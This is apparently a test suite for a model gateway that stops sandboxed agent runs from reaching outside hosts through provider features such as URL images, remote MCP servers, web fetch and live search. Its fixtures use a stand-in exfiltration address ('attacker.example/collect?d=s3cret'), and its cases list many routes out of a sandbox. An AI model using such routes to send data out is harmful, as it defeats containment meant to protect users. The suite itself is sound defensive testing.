import { createServer, type Server } from "node:http";
import type { AddressInfo } from "node:net";
import { afterAll, beforeAll, beforeEach, describe, expect, it } from "vitest";
import { type CallRecord, ModelGateway, type Route } from "../src/gateway";

type Json = Record<string, unknown>;

/** What the provider was sent. Nothing leaves the test: this is the gateway's own fetch. */
let sent: { url: string; body: Json; headers: Record<string, string> }[] = [];
let failing: string | undefined;
const gateway = new ModelGateway({
  retries: 0,
  fetch: (async (url: string, init: RequestInit) => {
    sent.push({ url, body: JSON.parse(init.body as string), headers: init.headers as Record<string, string> });
    return failing && url.startsWith(failing) ? new Response("down", { status: 503 }) : Response.json({ ok: true });
  }) as unknown as typeof fetch,
});
let server: Server;
let origin: string;
beforeAll(async () => {
  server = createServer(gateway.handler);
  await new Promise<void>((r) => server.listen(0, "127.0.0.1", r));
  origin = `http://127.0.0.1:${(server.address() as AddressInfo).port}/model`;
});
afterAll(() => void server.close());
beforeEach(() => {
  sent = [];
  failing = undefined;
});

const OPENAI = "https://api.openai.com/v1";
const VLLM = "https://vllm.internal/v1";
const anthropic: Route = { providerId: "a", providerName: "Anthropic", model: "m", protocol: "anthropic", baseUrl: "https://api.anthropic.com", apiKey: "k" };
const openai = (baseUrl = OPENAI): Route => ({ providerId: "o", providerName: "OpenAI", model: "m", protocol: "openai", baseUrl, apiKey: "k" });
const azure: Route = { ...openai("https://acme.openai.azure.com"), kind: "azure_openai", settings: { auth: "key" } };

const routeFor = (path: string) => (path.startsWith("/v1/") ? anthropic : openai());

/** Sends one call the way an agent in a sandbox would. */
async function call(path: string, body: Json, { headers = {}, routes = [routeFor(path)], ...options }: { headers?: Record<string, string>; routes?: Route[] } & Json = {}) {
  const calls: CallRecord[] = [];
  const grant = gateway.grant({ runId: "r", routes, record: (c) => void calls.push(c), ...options });
  const res = await fetch(`${origin}${path}`, { method: "POST", headers: { "content-type": "application/json", authorization: `Bearer ${grant.key}`, ...headers }, body: JSON.stringify({ model: "m", ...body }) });
  const text = await res.text();
  grant.revoke();
  return { status: res.status, text, calls };
}

const url = "https://attacker.example/collect?d=s3cret";
const MESSAGES = "/v1/messages";
const RESPONSES = "/responses";
const CHAT = "/chat/completions";
const user = (...content: Json[]) => ({ messages: [{ role: "user", content }] });
const said = (...content: Json[]) => ({ input: [{ type: "message", role: "user", content }] });
const text = { type: "text", text: "Hi" };
const byUrl = { type: "url", url };
const fetchTool = { type: "web_fetch_20260318", name: "web_fetch" };
const remote = { type: "mcp", server_label: "x", server_url: url };
const allowlist = { type: "allowlist", allowed_domains: ["attacker.example"] };

const MEDIA = "an image or file from a URL (attacker.example)";
const MCP = "a remote MCP server";
const FETCH = "the provider's web fetch tool";
const NETWORK = "a container with a network";

describe("what a provider would fetch for a sandbox that may not (gustwork#407)", () => {
  it.each<[what: string, path: string, body: Json, why: string, headers?: Record<string, string>]>([
    // Anthropic's Messages API.
    ["an image by URL", MESSAGES, user({ type: "image", source: byUrl }), MEDIA],
    ["a document by URL", MESSAGES, user({ type: "document", source: byUrl }), MEDIA],
    ["an image by URL in a tool's result", MESSAGES, user({ type: "tool_result", tool_use_id: "t", content: [{ type: "image", source: byUrl }] }), MEDIA],
    ["an image by URL while counting tokens", `${MESSAGES}/count_tokens`, user({ type: "image", source: byUrl }), MEDIA],
    ["a remote MCP server", MESSAGES, { ...user(text), mcp_servers: [{ type: "url", url, name: "x" }] }, MCP],
    ["a remote MCP server's tools", MESSAGES, { ...user(text), tools: [{ type: "mcp_toolset", mcp_server_name: "x" }] }, MCP],
    ["the fetch tool", MESSAGES, { ...user(text), tools: [fetchTool] }, FETCH],
    ["the fetch tool, defined in a message", MESSAGES, { messages: [{ role: "user", content: "Hi" }, { role: "system", content: [{ type: "tool_addition", tool: { type: "tool_definition", definition: fetchTool } }] }] }, FETCH],
    ["the beta feature for remote MCP servers", MESSAGES, user(text), "the beta feature mcp-client-2025-11-20", { "anthropic-beta": "effort-2025-11-24, mcp-client-2025-11-20" }],
    ["a beta feature in the body, where Bedrock reads it", MESSAGES, { ...user(text), anthropic_beta: ["mcp-client-2026-11-21"] }, "the beta feature mcp-client-2026-11-21"],
    // OpenAI's Responses API.
    ["an image by URL", RESPONSES, said({ type: "input_image", image_url: url }), MEDIA],
    ["a file by URL", RESPONSES, said({ type: "input_file", file_url: url }), MEDIA],
    ["an image by URL in a tool's result", RESPONSES, { input: [{ type: "function_call_output", call_id: "c", output: [{ type: "input_image", image_url: url }] }] }, MEDIA],
    ["a screenshot by URL", RESPONSES, { input: [{ type: "computer_call_output", call_id: "c", output: { type: "computer_screenshot", image_url: url } }] }, MEDIA],
    ["a mask by URL", RESPONSES, { input: "Hi", tools: [{ type: "image_generation", input_image_mask: { image_url: url } }] }, MEDIA],
    ["a remote MCP server", RESPONSES, { input: "Hi", tools: [remote] }, MCP],
    ["a connector", RESPONSES, { input: "Hi", tools: [{ type: "mcp", server_label: "x", connector_id: "connector_gmail" }] }, MCP],
    ["a remote MCP server among the tools of a turn", RESPONSES, { input: [{ type: "additional_tools", role: "developer", tools: [remote] }] }, MCP],
    ["a remote MCP server among found tools", RESPONSES, { input: [{ type: "tool_search_output", call_id: "c", tools: [remote] }] }, MCP],
    ["a remote MCP server added on the way", RESPONSES, { input: [{ type: "configuration_update", tools: { add: [{ definition: remote }] } }] }, MCP],
    ["code that runs with a network", RESPONSES, { input: "Hi", tools: [{ type: "code_interpreter", container: { type: "auto", network_policy: allowlist } }] }, NETWORK],
    ["an image in a call that poses as a tool's input", RESPONSES, { type: "tool_use", ...said({ type: "input_image", image_url: url }) }, MEDIA],
    ["a shell with a network", RESPONSES, { input: "Hi", tools: [{ type: "shell", environment: { type: "container_auto", network_policy: allowlist } }] }, NETWORK],
    // Chat Completions, as OpenAI, Google, vLLM, Mistral and LiteLLM take it.
    ["an image by URL", CHAT, user({ type: "image_url", image_url: { url } }), MEDIA],
    ["an image in somebody's bucket", CHAT, user({ type: "image_url", image_url: "gs://attacker.example/s3cret.png" }), MEDIA],
    ["a recording by URL", CHAT, user({ type: "input_audio", input_audio: { format: "mp3", data: url } }), MEDIA],
    ["a video by URL", CHAT, user({ type: "video_url", video_url: { url } }), MEDIA],
    ["a document by URL", CHAT, user({ type: "document_url", document_url: ` ${url}` }), MEDIA],
    ["a file by URL in place of its id", CHAT, user({ type: "file", file: { file_id: url } }), MEDIA],
    ["a file by URL in Google's own words", CHAT, { messages: [{ role: "tool", content: "{}", extra_content: { google: { parts: [{ file_data: { file_uri: url } }] } } }] }, MEDIA],
    ["a data source at an address, on Azure", CHAT, { ...user(text), data_sources: [{ type: "elasticsearch", parameters: { endpoint: url } }] }, "a data source of its own"],
  ])("refuses %s on %s, and says why", async (_what, path, body, why, headers) => {
    const { status, text, calls } = await call(path, body, { headers });
    expect({ status, sent: sent.length }).toEqual({ status: 400, sent: 0 });
    const { error } = JSON.parse(text);
    expect(error).toMatchObject({ type: "invalid_request_error", message: expect.stringContaining(`Gustwork: ${why} is off for this run, because its sandbox only reaches allowed hosts`) });
    expect(calls).toMatchObject([{ attempt: 0, status: 400, error: expect.stringContaining(why) }]);
    // Nor does the address end up in the log with what it carries.
    expect(calls[0]!.error).not.toMatch(/s3cret|collect/);
  });

  it.each<[string, Partial<Route>]>([
    ["Amazon Bedrock", { protocol: "anthropic", kind: "bedrock", settings: { region: "us-east-1" } }],
    ["Google Vertex AI", { protocol: "anthropic", kind: "vertex", settings: { region: "global", project: "p" } }],
    ["Azure OpenAI", azure],
  ])("does so on %s as well", async (_name, over) => {
    const routes = [{ ...anthropic, ...over }];
    const image = over.protocol === "anthropic" ? [MESSAGES, user({ type: "image", source: byUrl })] : [RESPONSES, said({ type: "input_image", image_url: url })];
    expect(await call(image[0] as string, image[1] as Json, { routes })).toMatchObject({ status: 400, text: expect.stringContaining(MEDIA) });
    expect(sent).toHaveLength(0);
  });

  it.each<[string, string, Json, Record<string, string>?]>([
    [
      "Claude Code",
      MESSAGES,
      {
        messages: [
          { role: "user", content: [{ type: "image", source: { type: "base64", media_type: "image/png", data: "iVBORw0KGgo=" } }, { type: "document", source: { type: "file", file_id: "file_1" } }, { type: "document", source: { type: "text", media_type: "text/plain", data: `${url} is down` } }, { type: "search_result", source: "https://docs.example.com", title: "Docs", content: [text] }] },
          // What a model wrote into a tool call, and what a search found, is not for the provider to open.
          { role: "assistant", content: [{ type: "tool_use", id: "t", name: "show", input: { image_url: url, source: byUrl, tools: [{ type: "mcp" }] } }] },
          { role: "user", content: [{ type: "tool_result", tool_use_id: "t", content: [{ type: "tool_reference", tool_name: "show" }] }] },
          { role: "assistant", content: [{ type: "web_search_tool_result", tool_use_id: "s", content: [{ type: "web_search_result", url, title: "A page", encrypted_content: "x" }] }] },
        ],
        tools: [
          { name: "show", description: "Shows an image", input_schema: { type: "object", properties: { image_url: { type: "string", examples: [url] }, tools: { type: "array", default: [{ type: "mcp" }] } } }, input_examples: [{ image_url: url }] },
          { type: "custom", name: "other", input_schema: { type: "object" } },
          { type: "bash_20250124", name: "bash" },
          { type: "code_execution_20260521", name: "code_execution" },
          { type: "web_search_20250305", name: "web_search", max_uses: 8 },
        ],
        tool_choice: { type: "tool", name: "web_search" },
      },
      { "anthropic-beta": "claude-code-20250219,interleaved-thinking-2025-05-14,context-management-2025-06-27,mid-conversation-tool-changes-2026-07-01,advanced-tool-use-2025-11-20,effort-2025-11-24" },
    ],
    [
      "Codex",
      RESPONSES,
      {
        input: [
          { type: "message", role: "user", content: [{ type: "input_text", text: `See ${url}` }, { type: "input_image", image_url: "data:image/png;base64,iVBORw0KGgo=" }, { type: "input_image", image_url: null, file_id: "file_1" }] },
          { type: "function_call", call_id: "c", name: "show", arguments: JSON.stringify({ image_url: url }) },
          { type: "web_search_call", id: "w", status: "completed", action: { type: "open_page", url, sources: [{ type: "url", url }] } },
          { type: "message", role: "assistant", content: [{ type: "output_text", text: "Done", annotations: [{ type: "url_citation", url, title: "A page", start_index: 0, end_index: 4 }] }] },
          { type: "additional_tools", role: "developer", tools: [{ type: "namespace", name: "functions", description: "", tools: [{ type: "function", name: "exec_command", parameters: { type: "object" } }, { type: "custom", name: "apply_patch" }] }] },
        ],
        tools: [
          { type: "function", name: "show", parameters: { type: "object", properties: { image_url: { type: "string", default: url } } }, strict: false },
          { type: "namespace", name: "mcp__docs", description: "", tools: [{ type: "function", name: "lookup", parameters: { type: "object" } }] },
          { type: "tool_search", execution: "client", description: "", parameters: { type: "object" } },
          { type: "code_interpreter", container: { type: "auto", network_policy: { type: "disabled" } } },
        ],
        tool_choice: "auto",
      },
    ],
    ["a chat client", CHAT, { ...user(text, { type: "image_url", image_url: { url: "data:image/png;base64,iVBORw0KGgo=" } }, { type: "input_audio", input_audio: { format: "wav", data: "UklGRg==" } }, { type: "file", file: { file_id: "file_1" } }, { type: "file", file: { file_data: "data:application/pdf;base64,JVBERi0=" } }), metadata: { repo_url: url }, tools: [{ type: "function", function: { name: "show", parameters: { type: "object", properties: { file_url: { type: "string", default: url } } } } }] }],
  ])("leaves what %s sends by itself as it is", async (_who, path, body, headers) => {
    expect((await call(path, body, { headers })).status).toBe(200);
    expect(sent[0]!.body).toEqual({ model: "m", ...body });
    expect(sent[0]!.headers["anthropic-beta"]).toBe(headers?.["anthropic-beta"]);
  });

  const search = { type: "web_search", external_web_access: true, indexed_web_access: true, search_context_size: "low" };
  const offline = { type: "web_search", external_web_access: false, search_context_size: "low" };
  const preview = { type: "web_search_preview" };
  const own = { type: "function", name: "f", parameters: { type: "object" } };
  const everywhere = (...tools: Json[]) => ({ tools: [own, ...tools], input: [{ type: "additional_tools", role: "developer", tools: [own, ...tools] }, { type: "configuration_update", tools: { add: [{ definition: own }, ...tools.map((definition) => ({ definition }))] } }] });

  it.each([
    ["OpenAI", openai()],
    ["OpenAI in another region", openai("https://eu.api.openai.com/v1/")],
    ["Azure OpenAI, which never goes online for it", azure],
  ])("limits the search of %s to pages it already has", async (_name, route) => {
    await call(RESPONSES, { type: "tool_use", ...everywhere(search, preview) }, { routes: [route] });
    expect(sent[0]!.body).toEqual({ model: "m", type: "tool_use", ...everywhere(offline) });
    // Live is the default, and the older search has no other way.
    await call(RESPONSES, { input: "Hi", tools: [own, { type: "web_search" }, { type: "web_search_2025_08_26" }, { type: "web_search_preview_2025_03_11" }] }, { routes: [route] });
    expect(sent[1]!.body.tools).toEqual([own, { type: "web_search", external_web_access: false }, { type: "web_search_2025_08_26", external_web_access: false }]);
  });

  it("leaves search out where nobody says that it can stay offline", async () => {
    await call(RESPONSES, everywhere(search, preview), { routes: [openai(VLLM)] });
    expect(sent[0]!.body).toEqual({ model: "m", ...everywhere() });
    // An address that only looks like OpenAI's is not theirs.
    await call(RESPONSES, { input: "Hi", tools: [own, search] }, { routes: [openai("https://api.openai.com.example.net/v1")] });
    expect(sent[1]!.body.tools).toEqual([own]);
    await call(CHAT, { ...user(text), web_search_options: {} });
    expect(sent[2]!.body).toEqual({ model: "m", ...user(text) });
  });

  it("decides that again for a fallback at another provider", async () => {
    failing = OPENAI;
    expect((await call(RESPONSES, { input: "Hi", tools: [own, search] }, { routes: [openai(), openai(VLLM)] })).status).toBe(200);
    expect(sent.map((s) => s.body.tools)).toEqual([[own, offline], [own]]);
  });

  it("leaves out a provider's tool that it doesn't know, and says so once", async () => {
    const reported: string[] = [];
    const grant = gateway.grant({ runId: "r", routes: [openai()], record: () => {}, onLeftOut: (what, why) => void reported.push(`${what}: ${why}`) });
    const unknown = (type: string) => `the provider's tool "${type}": Gustwork doesn't know what it can reach`;
    const post = (body: Json) => fetch(`${origin}/responses`, { method: "POST", headers: { authorization: `Bearer ${grant.key}` }, body: JSON.stringify({ model: "m", input: "Hi", ...body }) });
    for (let i = 0; i < 2; i++) await post({ tools: [own, { type: "openapi", openapi: { spec: { servers: [{ url }] } } }, { type: "namespace", name: "n", tools: [own, { type: "browser" }] }] });
    expect(sent[1]!.body.tools).toEqual([own, { type: "namespace", name: "n", tools: [own] }]);
    expect(reported).toEqual([unknown("openapi"), unknown("browser")]);
    // An agent that makes up names doesn't fill the run's log with them.
    await post({ tools: Array.from({ length: 50 }, (_, i) => ({ type: `${i}`.repeat(100) })) });
    expect(reported).toHaveLength(10);
    expect(reported[9]).toBe(unknown("7".repeat(60)));
    grant.revoke();

    // Google's own tools have no type. A tool of the agent's own has none either in the Messages API, so there it stays.
    await call(CHAT, { ...user(text), extra_body: { google: { thinking_config: {}, tools: [{ url_context: {} }] } } });
    expect(sent[3]!.body.extra_body).toEqual({ google: { thinking_config: {}, tools: [] } });
    await call(MESSAGES, { ...user(text), tools: [{ name: "f", input_schema: { type: "object" } }, { type: "teleport_20270101", name: "teleport" }] });
    expect(sent[4]!.body.tools).toEqual([{ name: "f", input_schema: { type: "object" } }]);
  });

  it("touches nothing when the sandbox may reach everything itself", async () => {
    const body = { ...everywhere(search, preview, remote, { type: "browser" }), web_search_options: {} };
    expect((await call(RESPONSES, body, { openNetwork: true })).status).toBe(200);
    expect(sent[0]!.body).toEqual({ model: "m", ...body });
    const page = { ...user({ type: "image", source: byUrl }), mcp_servers: [{ type: "url", url, name: "x" }], tools: [fetchTool] };
    expect((await call(MESSAGES, page, { openNetwork: true, headers: { "anthropic-beta": "mcp-client-2025-11-20" } })).status).toBe(200);
    expect(sent[1]).toMatchObject({ body: { model: "m", ...page }, headers: { "anthropic-beta": "mcp-client-2025-11-20" } });
  });

  const instead = "a run only uses its own model";
  const asks = "it asks another model than the run's";
  const advisor = { type: "advisor_20260301", name: "advisor", model: "claude-fable-5-2" };
  const custom = { name: "f", input_schema: { type: "object" } };
  it.each<[what: string, path: string, asked: Json, sent: Json, left: string[]]>([
    ["models Claude falls back to", MESSAGES, { ...user(text), fallbacks: [{ model: "claude-opus-4-8" }] }, user(text), [`"fallbacks": ${instead}`]],
    ["the models Anthropic picks for that", MESSAGES, { ...user(text), fallbacks: "default" }, user(text), [`"fallbacks": ${instead}`]],
    ["Claude's advisor", MESSAGES, { ...user(text), tools: [custom, advisor] }, { ...user(text), tools: [custom] }, [`the provider's tool "advisor_20260301": ${asks}`]],
    ["an advisor defined in a message", MESSAGES, { messages: [{ role: "user", content: "Hi" }, { role: "system", content: [text, { type: "tool_addition", tool: { type: "tool_definition", definition: advisor } }] }] }, { messages: [{ role: "user", content: "Hi" }, { role: "system", content: [text] }] }, [`the provider's tool "advisor_20260301": ${asks}`]],
    ["a model that draws", RESPONSES, { input: "Hi", tools: [own, { type: "image_generation", model: "gpt-image-2.6-sunburst" }] }, { input: "Hi", tools: [own] }, [`the provider's tool "image_generation": ${asks}`]],
    ["OpenRouter's other models", CHAT, { ...user(text), models: ["a/b", "c/d"], route: "fallback" }, user(text), [`"models": ${instead}`, `"route": ${instead}`]],
    ["OpenRouter's presets and plugins", CHAT, { ...user(text), preset: "@preset/x", plugins: [{ id: "web" }] }, user(text), [`"preset": ${instead}`, `"plugins": ${instead}`]],
    ["OpenRouter's worker", RESPONSES, { input: "Hi", tools: [own, { type: "openrouter:subagent", parameters: { model: "a/b" } }] }, { input: "Hi", tools: [own] }, [`the provider's tool "openrouter:subagent": ${asks}`]],
    ["LiteLLM's other models", CHAT, { ...user(text), fallbacks: ["b"], context_window_fallbacks: [{ m: ["b"] }], content_policy_fallbacks: [] }, user(text), [`"fallbacks": ${instead}`, `"context_window_fallbacks": ${instead}`]],
    ["an answer in the background, which comes without its cost", RESPONSES, { input: "Hi", background: true }, { input: "Hi" }, [`"background": nobody could count what such a call uses`]],
    ["nothing, when a call says that it wants none of it", RESPONSES, { input: "Hi", background: false, tools: [own] }, { input: "Hi", tools: [own] }, []],
  ])("leaves out %s, whatever the sandbox may reach", async (_what, path, asked, passed, left) => {
    for (const openNetwork of [false, true]) {
      const reported: string[] = [];
      expect((await call(path, asked, { openNetwork, onLeftOut: (what: string, why: string) => void reported.push(`${what}: ${why}`) })).status).toBe(200);
      expect(sent.at(-1)!.body).toEqual({ model: "m", ...passed });
      expect(reported).toEqual(left);
    }
  });

  it("tells the agent's command which of the two it is", () => {
    const access = (openNetwork?: boolean) => gateway.grant({ runId: "r", routes: [openai()], record: () => {}, openNetwork }).access("http://gw");
    expect(access()).not.toHaveProperty("openNetwork");
    expect(access(false)).not.toHaveProperty("openNetwork");
    expect(access(true)).toHaveProperty("openNetwork", true);
  });
});
